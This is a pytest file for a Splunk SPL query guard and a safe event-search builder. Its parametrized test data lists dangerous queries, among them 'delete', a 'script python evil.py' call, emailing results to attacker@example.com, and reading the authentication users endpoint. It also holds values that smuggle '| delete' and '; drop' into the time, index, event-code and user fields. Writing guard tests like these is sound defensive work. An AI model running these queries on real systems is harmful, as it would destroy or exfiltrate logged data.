"""SPL safety guardrail and query-builder tests."""

from __future__ import annotations

import pytest

from app.integrations.splunk.spl_guard import (
    build_safe_event_search,
    check_spl_safety,
    prepare_spl_for_search_job,
    validate_time_spec,
)


@pytest.mark.parametrize(
    "bad_spl",
    [
        "",
        "index=main | delete",
        "index=main | script python evil.py",
        "index=main | outputlookup users.csv",
        "index=main | collect index=other",
        "index=main | sendemail to=attacker@example.com",
        "| rest /services/authentication/users",
        "index=main | savedsearch Foo",
        "index=main\x00 | stats count",
    ],
)
def test_check_spl_safety_rejects_dangerous_queries(bad_spl: str) -> None:
    assert len(check_spl_safety(bad_spl)) > 0


def test_prepare_spl_for_search_job_normalizes_prefix() -> None:
    assert prepare_spl_for_search_job("index=main EventCode=4625") == (
        "search index=main EventCode=4625"
    )
    assert prepare_spl_for_search_job("search index=main") == "search index=main"
    assert prepare_spl_for_search_job("| makeresults count=1") == "| makeresults count=1"


def test_validate_time_spec_accepts_valid_and_rejects_injection() -> None:
    assert validate_time_spec("-15m", "earliest_time") == "-15m"
    assert validate_time_spec("now", "latest_time") == "now"
    assert validate_time_spec("2026-12-10T10:00:00Z", "earliest_time") == "2026-12-10T10:00:00Z"

    with pytest.raises(ValueError):
        validate_time_spec("-15m | delete", "earliest_time")


def test_build_safe_event_search_escapes_and_validates_inputs() -> None:
    query = build_safe_event_search(
        index_name="wineventlog",
        event_code="4625",
        host='WIN-"LAB"',
        user="alice",
        source_ip="10.0.0.5",
    )
    assert query.startswith("search index=wineventlog EventCode=4625")
    assert 'host="WIN-\\"LAB\\""' in query
    assert '(user="alice" OR Account_Name="alice")' in query

    wildcard = build_safe_event_search(
        index_name="*", source="WinEventLog:Security", keyword="SentinelX_Test | delete"
    )
    assert wildcard.startswith('search index=* source="WinEventLog:Security"')
    assert '"SentinelX_Test | delete"' in wildcard

    with pytest.raises(ValueError):
        build_safe_event_search(index_name="* | delete")

    with pytest.raises(ValueError):
        build_safe_event_search(index_name="main | delete")

    with pytest.raises(ValueError):
        build_safe_event_search(index_name="main", event_code="4625; drop")

    with pytest.raises(ValueError):
        build_safe_event_search(index_name="main", user="alice\n| delete")
